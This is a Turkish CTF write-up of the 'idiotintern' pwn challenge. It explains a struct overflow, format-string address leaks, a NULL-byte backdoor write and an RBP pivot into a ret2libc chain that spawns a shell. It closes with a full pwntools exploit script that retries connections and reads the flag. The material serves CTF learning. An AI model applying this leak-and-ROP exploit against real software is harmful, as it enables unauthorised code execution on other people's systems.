---
title: "Idiotintern Pwn Çözümü"
date: 2026-12-18 17:00:00 +0300
categories: [CTF, Pwn]
tags: [ctf, pwn, binary-exploitation, rop, ret2libc, format-string]
lang: tr
description: "Struct overflow, format string, NULL-byte write ve RBP pivotu ile idiotintern CTF çözümü."
---


> **Source:** KTUSEC Cybersea CTF — idiotintern
mü

Selam arkadaşlar. umarım iyisinizidir.

Bugün KTUSEC Cybersea etkinliğinden kalan pwn sorusunu çözeceğiz. Çözümde kendi yaptığım yorumları da AI Slop metin olmaksızın size de doğal şekilde yansıtmak istiyorum. Bu konunun uzmanı değilim, daha önce sadece CTF'lerden tecrübem oldu. Bu soru 2. ROP deneyimim olacak.

---

## Binary Korumaları

Checksec ile binary'i kontrol edelim:

![Checksec çıktısı](checksec.png)

PIE ve ASLR açık (default ubuntu imajı olması sebebiyle) libc ve binary adresi rastgele olacak, dest adresler için leak gerekli.

NX açık, RIP kontrolümüz olsa bile kafamıza göre shellcode çalıştıramayacağız. Büyük ihtimalle ROP yapacağız.

Full RELRO ve IBT/SHSTK hakkında en ufak fikrim yok, gerekirse bi araştırırız.

---

## İlk Zafiyet: Struct Overflow

Soruya ilk baktığımda buffer[] ve scanf kullanımı dikkatimi çekti, daha önce çözdüğüm sorulardan bu kullanım belki bir overflow olabileceğini kontrol etmek istedim. Ayrıca çoğu durumda scanf'in güvensiz olduğunu biliyorum.

![scanf kullanımı üzerine görsel](chinese.jpg)

Koda baktığımda 34+nullterm=35 byte yazabiliyoruz. Buffer 32 byte tanımlanmış, burada en fazla 3 byte (2 byte + 1 null padding) yazabildiğimizi görebiliyorum.

```c
sscanf(input_username, "%34s", state->current_user);

typedef struct {
    char current_user[32];
    uint8_t is_authenticated;
    uint8_t privilege_level;
} ServerState;
```

Main fonksiyonunun dissassembly çıktısına baktığımızda karşımızda böyle bir stack yapısı olduğunu yorumluyoruz.

![Main disassembly ve struct alanları](structmesafeler.png)

```text
RBP+0x08 0x7fffffffe478 saved_RIP
RBP      0x7fffffffe470 saved_RBP
RBP-0x0F              privilege_level  <--- En fazla buraya kadar yazabiliriz. (Overflow)
RBP-0x10              is_authenticated (Overflow)
RBP-0x11              current_user[31]
   ...
RBP-0x2F              current_user[1]
RBP-0x30              current_user[0]  <--- veri girişimizin başladığı yer
```

Bir overflow ve bariz iki değişken üzerinde overwrite yeteneğimizi gördük, bu kısımdan sonra source kodu inceleyerek bir plan yapacağız.

---

## Login Akışı ve Kullanıcı Kontrolü

![Administrator dalı](fakeadmin.png)

Hoşgeldin Administrator mesajını alabileceğimiz bir path mevcut ama bunun kodda tamamen yanıltıcı ve işlevsiz olduğunu görüyorum.

![Backdoor ve special_for_guest dalları](erisimvar_ikisi.png)

Aşağı satırlara baktığımızda bizi iki fonksiyon karşılıyor bu fonksiyonları elimizdeki overflow yeteneğini kullanarak erişim elde edebiliriz.

Diğer bir ek kontrol ise login olurken geçerli bir kullanıcı seçilmesi gerekiyor. Ancak bu kontrol'de zafiyetli olarak bırakılmış. Strcmp'in son argümanı en fazla belirtilen rakam kadar karşılaştırma yapıyor. Bu da şu anlama geliyor: "admin" ve "user" stringlerinin karakter uzunluğu kadar bir girdi girersek aslında bunun üzerine yazacağımız veriler için de geçerli kullanıcı sayılacağız.

![Kullanıcı karşılaştırma kodu](usercontrol.png)

---

## Format String ve Adres Sızıntıları

![special_for_guest fonksiyonu](specialforguest.png)

Kodda bariz format string vulnerability gözümüze çarpıyor. %n gibi formatlara ihtiyacımız yok, rbp base ve libc adresleri bizim için yeterli olacaktır. %p pointer formatını kullanarak bellekte istediğimiz şekilde adresleri dump edebiliriz.

### Neden Leak'e İhtiyacımız Var?

Bizim neden Leak'e ihtiyacımız var? sorusunu cevaplayayım öncelikle PIE ve ASLR default olarak bu ubuntu imajında açık olması nedeniyle doğru şekilde ROP chaining için bize exact runtime base adresleri gerekli. Fonksiyonlara ait runtime adresler ve değişen leaklediğimiz fonksiyon adresleri arasındaki mesafe aslında hiçbir zaman değişmiyor. Şöyle düşünebilirsiniz: Ahmet ve mehmet arasındaki yaş farkı 10 olsun, seneler geçse de bu yaş farkı aynı kalacak. Biz de bu yaş farkını (offseti yani uzaklığı) buluyoruz kısaca. Bir de şunu ekleyeyim, GDB'de aynı adresleri görsek de bunun sebebi debuggerin ASLR'yi default olarak kapatmasından kaynaklı.

### Libc Offsetinin Bulunması

Elimizdeki leak'i kullanarak rop chain yapmadan önce bizim için gerekli olan bi Libc'nin offseti var. Bunu ben şu yöntemle buldum:

Main tam başlarken (prologue başlamadan önce yani) bu esnada stack pointer'in (RSP) bize Libc'nin return adresini vermesini bekliyoruz.

Return adress-proc base=Libc offset işlemini yaparak bu değeri bulabiliriz (game hacking özlemi giderildi)

![Libc offset hesabı](libcoffset.png)

ROP chaining'de pivot noktamız main stack frame'i olacağı için bize main'in RBP registeri da gerekli olacak. İlgili değeri peyderpey ilerleyerek %14$p değerine denk geldiğini görüyorum. Yine benzer şekilde libc global bir library olduğu için proc mapping / symbol tablosundan da %57$p denk geldiğini görüyorum. Bu leak'ler bizim için şimdilik yeterli.

![%57$p ve libc sembolü](57.png)

![main_rbp ve libc leak çıktıları](leakfull_mainrbp.png)

---

## ROP Zincirini Nereye Yazacağız?

Tamam da biz chaini nereye yazacağız dediğinizi duyar gibiyim. Zaten bunun için sadece iki user input alanımız var.

Biri username kısmı zaten oraya yazdığımız ilk %34s'i scanf login handling'e kopyalıyor geriye yine 93 byte kalıyor ama bizim için işlevli mi biraz düşünmek için bekleyebilir.

Biri de password kısmı orada harika 128 byte bi alanımız var. Eğer main stack frame'inin tepesindeki libc return adresine uzanabilip yazabilirsek ROP chainimizi başlatmış oluruz. (Düzeltme: Alt paragrafta açıklıyorum, doğrudan mainin libc return adresine yazamıyoruz ama dolaylı yoldan bize bi kapı açılıyor. O kapı da backdoor zaten :D )

![Password buffer alanının main içinde sıfırlanması](passwordbuf1.png)

![Password buffer alanının main içinde sıfırlanması](passwordbuf2.png)

Görüldüğü üzere bu iki adres, ASLR kapalı durumda iken elde ettiğimiz temsili password buffer başlangıç ve bitiş adresleridir.

---

## Backdoor ve Pivot Denemeleri

Gelelim backdoor'a. Backdoor argüman olarak verdiğimiz adresin ilk byte'ini sıfırlıyor. (LSB'sini sıfırlıyor.) Bunun üzerinden bi plan yapmalıyız çünkü bu bizim exploitin giriş noktası olacak. Ek olarak da binary'imiz little endian, bunu da göz önünde bulundurmalıyız.

### DENEME #1

İlk düşündüğüm backdoor'a argüman olarak main'den libc'ye return adresini verirsek belki bi yönlendirme yaparız diye düşündüm. Ancak bu değeri vermemiz hiçbir ifade etmeyecek çünkü return ettiğimiz yer bizim yazma iznimiz olan bi yer değil. Zaten yazma iznimiz de olsa son ilk baytı sadece sıfırlayabilyoruz. Diğer bir çözüm de Saved RIP'e öyle bir değer verelim ki bu değer password bufferi içerisinde olsun ve bizim ROP'umuzun başına denk gelsin. Ancak düşündüğümüzde bunu da yapamayız çünkü password buffer'a yazma iznimiz var ancak NX yüzünden yazsak da çalıştıramayacağız.

Artık bir ihtimal kalıyor, biz eğer argüman olarak main stack referansımız saved RBP'yi verirsek (Backdoor stack frame'inde olacağımız için M-0x150) tüm stack buna göre değişecek (uzaklıklar değişmeyecek tabii ki)

Backdoor fonksiyonun stack frame'i içerisindeki maine ait saved RBP değerini tutan adres mevcut. Fonksiyon çıkışındaki "leave" ve "ret" instructionları sayesinde Main'in return işlemini farklı bir pivot noktası ile değiştirebiliriz.

Backdoor ret işlemi şu şekilde:

```text
RSP = B
RBP = [B] = M
RSP = B+8
ret → main+0x...
```

Biz eğer backdoor'a argüman olarak M-0x150 değerini verirsek RIP backdoor içerisine girdikten sonra dolaylı yoldan M değeri değişecek fotoğraftakine göre M = 0x00007fffffffe470 iken değişip C = 0x00007fffffffe400 olacak.

main'in leave işlemi ise şu şekilde:

```text
RSP = C = 0x7fffffffe400
RBP = [C]
RSP = C+8 = 0x7fffffffe408
[C+8] = [0x7fffffffe408]
```

Yani [C+8] = pop_rdi olursa exploitimiz başlıyor olacak. Program akışı çalıştırılabilir libc kodu üzerinden akışa devam edecek. Ancak üzücü bir haberim var 0x7fffffffe408 adresi bizim GDB'de (ASLR kapalı) iken hesapladığımız password buffer alanı dışında kalıyor. Yani bu noktada ASLR öyle çalışmalı ki 0x7fffffffe408 adresi bizim password buffer aralığında olması gerekiyor. Bunu yapmak için doğru adres hizalamasını yapmamız ve belki birkaç kez de programı tekrardan çalıştırmamız gerekecek.

---

## Pivot Offsetinin Hesaplanması

```text
Password bufferinin başlangıcı = V = M-0x140 = 0x7fffffffe330
Backdoor tarafından sıfırlanmış adres C = 0x7fffffffe400
Ret'in ilk gadgetinin adresi C+8 = 0x7fffffffe408
0x7fffffffe408 - 0x7fffffffe330 = 0xd8 = 216 (Bu sayı bizim buffera oldukça uzak)
```

![Backdoor saved-RBP ve pivot değerleri](backdoor_gosterim.png)


Çıkan 216 sayısı bizim exploitimizin başının password bufferindan uzaklığını temsil ediyor. Bizim bunu sınırlamamaız lazım bu değişkene t_off diyelim.

"pop_rdi" "/bin/sh" "ret" "system" bu gadgetler (8 bytelık adresler) toplam 4x8=32 byte ediyor. t_off = (C+8) - V ise

```text
end = t_off + 32 (Exploit'in bitiş adresi)
```

Bu bilgileri kullanarak exploitimizi yazabiliriz.

NOT:  password buffer   = main_rbp - 0x140 ve backdoor saved-rbp = main_rbp - 0x150  bu offsetleri debugger'dan kolayca edinebildiğimiz için ayrıca yazmadım.



---

## ROP Zincirinin Kurulması

ROP'u yazacağımız bölgeyi bulduktan sonra pwntools yardımı ile system("/bin/sh") ile bize shell verecek pwn camiası tarafından kabul gören aşağıdaki chaini kullanacağız.

```python
def build_v4(main_rbp, libc_base):
    libc.address = libc_base
    rop = ROP(libc)
    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
    ret     = rop.find_gadget(['ret'])[0]
    binsh   = next(libc.search(b'/bin/sh\x00'))
    system  = libc.sym['system']
    chain   = [pop_rdi, binsh, ret, system]
```

ROP chain'in yazarken dikkat etmemiz gereken önemli bir konu daha var. Bu konuda sorun yaşadığım için AI'dan yardım aldım. Şöyle ki eğer pivot ettiğimiz (yani chaini yazacağımız bölgede) return adreslerimiz dışında başka veriler de kalırsa chaini bozabildiğini öğrendim. Başka veriler derken kastettiğim şu,abiliyorsunuz ki exploit ederken backdoor ve special for guest fonksiyonlarını kullanmak için overflow ile state'i yönlendirmiştik, heh işte bu verilerin ROP esnasında olmaması lazım ki program normal bir şekilde stack'imize müdahele etmeden sonlanabilsin ve zafiyet başarılı olsun. Benzer şekilde ROP chain'imizde iki kez ret kullanmamızın sebebi de senkronizasyondan kaynaklanıyormuş (design by) eğer bulabilirsem kaynakçaya eklerim. Burada bu kısımları esgeçtiğim için çok zaman kaybettim, önemli bir konu.

Bu aşamaları da yaptıktan sonra exploit kodumuzu yazıp çalıştırabiliriz. 

![Exploitin calistirilmasi](ctf.png)

Ve flag'i elde ediyoruz.

```text
kexpctf{mak1ng_ch4ins_1s_4lw4ys_g00d}
```

Buraya kadar okuyup vakit ayırdığınız için teşekkür ederim herhangi bir sorunuz ve öneriniz olursa alperengece[at]protonmail.com adresinden ulaşabilirsiniz.


Exploit kodu:



```python
#!/usr/bin/env python3
from pwn import *
import re

context.arch = 'amd64'
context.log_level = 'info'

BINARY = './idiotintern'
LIBC_PATH = args.LIBC or '/lib/x86_64-linux-gnu/libc.so.6'

libc = ELF(LIBC_PATH, checksec=False)

OFF_LIBC = 0x2a1ca     # %57$p - 0x2a1ca = libc ELF base
V4_OFF   = 0x140       # password buffer   = main_rbp - 0x140
BD_RBP   = 0x150       # backdoor saved-rbp = main_rbp - 0x150 

def ovf_user(priv):
    u = b'admin' + b'A'*27 + bytes([0x01, priv & 0xff])
    assert len(u) == 34 and not any(c in b'\t\n\x0b\x0c\r ' for c in u)
    return u

def connect():
    if args.REMOTE:
        return remote(args.HOST or '127.0.0.1', int(args.PORT or 9999))
    return process(BINARY)

def leak(io):
    io.sendlineafter(b"quit): ", ovf_user(1))          # privilege=1 -> special_for_guest
    io.sendlineafter(b"Password: ", b'wrong')        
    io.recvuntil(b'Hello \n')
    io.send(b'%14$p|%15$p|%57$p')           
    d = io.recvuntil(b'\n', drop=True).strip().split(b'|')
    main_rbp  = int(d[0], 16)
    libc_base = int(d[2], 16) - OFF_LIBC
    return main_rbp, libc_base

def build_v4(main_rbp, libc_base):
    libc.address = libc_base
    rop = ROP(libc)
    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
    ret     = rop.find_gadget(['ret'])[0]
    binsh   = next(libc.search(b'/bin/sh\x00'))
    system  = libc.sym['system']
    chain   = [pop_rdi, binsh, ret, system]            # ret -> stack 16-align (movaps)

    lsb     = main_rbp & 0xff
    aligned = main_rbp & ~0xff
    v4      = main_rbp - V4_OFF
    t_off   = (aligned + 8) - v4                      
    end     = t_off + 8*len(chain)

    # Zincir V4 icinde olmali (S1=username'e tasmamali) ve fgets 127 sinirina sigmali.
    # end<=126 => lsb>=0xEA ; boylece payload+\n <= 127, desync olmaz.
    if not (t_off >= 0 and end <= 126):
        return None, lsb

    buf = bytearray(end)   # state'den kalan degiskenleri temizliyoruz burada nedenini blogda anlattım.
    for i, g in enumerate(chain):
        buf[t_off + 8*i : t_off + 8*i + 8] = p64(g)
    if b'\n' in bytes(buf):                             # 0x0a -> fgets bozar
        return None, lsb
    return bytes(buf), lsb

def attempt(io):
    main_rbp, libc_base = leak(io)
    payload, lsb = build_v4(main_rbp, libc_base)
    log.info("main_rbp=%#x lsb=%#x libc=%#x -> %s", main_rbp, lsb, libc_base,
             "OK" if payload else "lsb uygun degil (reconnect)")
    if payload is None:
        return None

    #privilege=0xFF -> backdoor ve password = ROP payload
    io.sendlineafter(b"quit): ", ovf_user(0xFF))
    io.sendlineafter(b"Password: ", payload)
    io.sendline(b"%x" % (main_rbp - BD_RBP))       
    io.recvuntil(b'Uh got crash')

    #stray \n -> username="" ; is_auth/priv=0 -> fonksiyon yok (yeni stray yok)
    io.recvuntil(b"Password: ")
    io.sendline(b"x")

    #main donus ve -> leave;ret pivot -> system("/bin/sh")
    io.recvuntil(b"quit): ")
    io.sendline(b"exit")

    # shell
    io.sendline(b"echo PWNED; cat /home/ctf/flag.txt 2>/dev/null; cat flag.txt 2>/dev/null; id")
    io.recvuntil(b"PWNED\n", timeout=5)
    out = io.recvrepeat(2.0)
    m = re.search(rb'(kexpctf|flag|ctf|FLAG)\{[^}]*\}', out)
    if m:
        log.success("FLAG = %s", m.group().decode(errors='replace'))
    else:
        log.info("shell cikti:\n%s", out.decode('latin1'))
    return out

def main():
    for i in range(1, 2001):
        log.info("=== try %d ===", i)
        io = connect()
        try:
            out = attempt(io)
            if out is not None:
                io.interactive()           # shell'e devam etmek istersen
                return
        except (EOFError, KeyboardInterrupt):
            pass
        except Exception as e:
            log.warning("hata: %r", e)
        finally:
            try: io.close()
            except Exception: pass
    log.failure("basarisiz (cok fazla deneme)")

if __name__ == '__main__':
    main()

```


